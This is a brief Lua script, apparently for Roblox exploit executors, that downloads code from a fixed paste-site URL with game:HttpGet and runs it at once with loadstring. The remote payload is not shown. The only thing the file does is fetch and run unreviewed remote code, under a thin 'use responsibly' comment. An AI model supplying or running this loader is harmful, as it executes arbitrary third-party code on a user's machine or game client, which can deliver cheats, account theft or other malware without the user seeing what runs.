--[[
    Roblox Script Loader
    This script loads and executes external Lua code from a given URL
    Use this responsibly and only from trusted sources
]]

-- Configuration
local url = "https://pastefy.app/knjnUJBi/raw"

-- Utility function to fetch and run remote code
local function fetchAndRunScript(scriptUrl)
    local success, result = pcall(function()
        return game:HttpGet(scriptUrl)
    end)

    if success then
        local scriptCode = result
        local runSuccess, runResult = pcall(function()
            return loadstring(scriptCode)()
        end)

        if not runSuccess then
            warn("Failed to run the script:", runResult)
        end
    else
        warn("Failed to fetch the script:", result)
    end
end

-- Execute
fetchAndRunScript(url)
